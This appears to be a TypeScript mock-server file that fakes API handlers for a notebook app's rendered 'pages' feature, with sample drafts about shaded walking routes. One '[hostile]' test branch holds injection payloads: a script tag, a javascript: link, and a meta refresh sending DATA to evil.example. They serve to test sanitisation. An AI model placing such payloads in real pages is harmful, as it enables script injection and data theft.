import { delay, http, HttpResponse } from "msw";
import { mockRoot, page, problem } from "../../mocks/helpers";
import { citation, citationMarkers, makeMessage } from "../../mocks/data";
import type { PageMessageData } from "./types";
export const scope = "feature";
const base = `${mockRoot}/notebooks/:nb`;
const records = new Map<string, PageMessageData[]>();
const draft = `# Shade that connects the city

A connected walking route makes shade useful throughout a journey. [[P1]]

## Prioritise the waiting places

Start with bus stops and crossings, where people stay exposed while waiting. [[P1]]

## Compare the approaches

| Approach | Strength | Trade-off |
| --- | --- | --- |
| Street trees | Shade along a route | Requires space and care |
| Built shelter | Shade at a fixed stop | Covers a smaller area |

These are planning considerations, not measured effects from this source.

## Check the gaps

\`\`\`flow LR
Map the route -> Identify exposed stops -> Observe on site
\`\`\`

Check different seasons before committing to a design. [[P1]]
`;
const chinese = `# 串連城市的遮蔭路線

連續的遮蔭讓日常步行更舒適。[[P1]]

## 優先改善等候空間

先從公車站與行人穿越道著手，減少等候時的曝曬。[[P1]]

## 比較兩種做法

| 做法 | 優點 | 取捨 |
| --- | --- | --- |
| 行道樹 | 沿路提供遮蔭 | 需要空間與養護 |
| 遮棚 | 在固定位置提供遮蔭 | 涵蓋範圍較小 |

這些是規劃上的考量，並非這份來源實測的成效。

## 確認路線缺口

\`\`\`flow LR
繪製路線 -> 找出曝曬站點 -> 現地觀察
\`\`\`

決定設計前，應觀察不同季節的情況。[[P1]]
`;
async function create(content = draft): Promise<PageMessageData> {
  const { render } =
    await import("../../../packages/page-renderer/index.js");
  const result = render({ draft: content, citations: { P1: citation } });
  return {
    ...makeMessage(content),
    format: "page",
    provenance: "derived",
    suggestions: [],
    page: {
      renderer_version: "glm-pages-1",
      lang: /[\u3400-\u9fff]/u.test(content.split("\n")[0]) ? "zh-TW" : "en",
      aliases: { P1: citation },
      blocks: result.ok ? result.blocks : [],
      warnings: [],
    },
  };
}
async function saved(nb: string) {
  if (!records.has(nb)) records.set(nb, [await create()]);
  return records.get(nb)!;
}
export const handlers = [
  http.get(`${base}/pages/status`, () =>
    HttpResponse.json({ available: true, reason: null, png_available: false }),
  ),
  http.get(`${base}/pages`, async ({ params, request }) =>
    page(
      (await saved(String(params.nb))).map((m) => ({
        id: m.id,
        thread_id: m.thread_id,
        title: m.content.split("\n")[0].replace(/^# /, ""),
        created_at: m.created_at,
      })),
      request,
    ),
  ),
  http.get(`${base}/messages/:id/page-data`, async ({ params }) => {
    const m = (await saved(String(params.nb))).find((m) => m.id === params.id);
    return m
      ? HttpResponse.json(m)
      : problem(404, "not_found", "Page unavailable");
  }),
  http.get(`${base}/messages/:id/page`, async ({ params }) => {
    const m = (await saved(String(params.nb))).find((m) => m.id === params.id);
    if (!m) return problem(404, "not_found", "Page unavailable");
    const { render } =
      await import("../../../packages/page-renderer/index.js");
    const result = render({ draft: m.content, citations: m.page?.aliases });
    return new HttpResponse(result.ok ? result.html : "", {
      headers: {
        "Content-Type": "text/html",
        "Content-Disposition": 'attachment; filename="page.html"',
      },
    });
  }),
  http.post(`${base}/messages/:id/page-feedback`, () =>
    HttpResponse.json({ id: "feedback" }, { status: 201 }),
  ),
  http.post(`${base}/pages/answers`, async ({ params, request }) => {
    const body = (await request.json()) as {
      question: string;
      format: string;
      stream: boolean;
      thread_id?: string;
    };
    const content = body.question.includes("[invalid]")
      ? "# Invalid\n\n## Claim\nUnknown [[P999]]"
      : body.question.includes("[hostile]")
        ? '# Untrusted text\n\n## Literal text\n<script>parent.hacked=true</script>\n\n<style>body{position:fixed;inset:0}</style>\n\nSee <code><meta/http-equiv="refresh"/content="0;url=https&colon;//evil.example/?d=DATA"></code>\n\n[bad](javascript:alert(1))\n\n[reference](https://example.org/research)\n\nA safe claim. [[P1]]\n'
        : body.question.includes("[oversized]")
          ? "# Large\n\n## Diagram\n```flow\n" +
            Array.from({ length: 80 }, (_, i) => "Node" + i).join(" -> ") +
            "\n```"
          : /[\u3400-\u9fff]/u.test(body.question)
            ? chinese
            : draft;
    const m = await create(content);
    if (body.thread_id) m.thread_id = body.thread_id;
    if (body.format === "markdown") {
      m.format = "markdown";
      m.content =
        "Shade along a continuous walking route improves the journey. [1]";
      m.markers = citationMarkers(m.content, m.citations ?? []);
      m.page = null;
    }
    (await saved(String(params.nb))).unshift(m);
    if (!body.stream) return HttpResponse.json({ assistant_message: m });
    let cancelled = false;
    const encoder = new TextEncoder();
    const stream = new ReadableStream({
      async start(controller) {
        const emit = (event: string, data: unknown) => {
          if (!cancelled)
            controller.enqueue(
              encoder.encode(
                `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`,
              ),
            );
        };
        emit("message.started", {
          assistant_message: {
            ...m,
            status: "streaming",
            content: "",
            markers: [],
            page: { ...m.page, aliases: {} },
          },
        });
        emit("page.context", { page: m.page });
        if (body.question.includes("[correct]")) {
          emit("delta", { text: "# Draft\n\n## Claim\nUnknown [[P999]]\n" });
          await delay(300);
          emit("page.reset", {});
        }
        for (const text of m.content.match(/[\s\S]{1,6}/g) ?? []) {
          await delay(5);
          if (cancelled) return;
          emit("delta", { text });
        }
        emit("message.completed", { message: m });
        if (!cancelled) controller.close();
      },
      cancel() {
        cancelled = true;
      },
    });
    return new HttpResponse(stream, {
      headers: { "Content-Type": "text/event-stream" },
    });
  }),
];
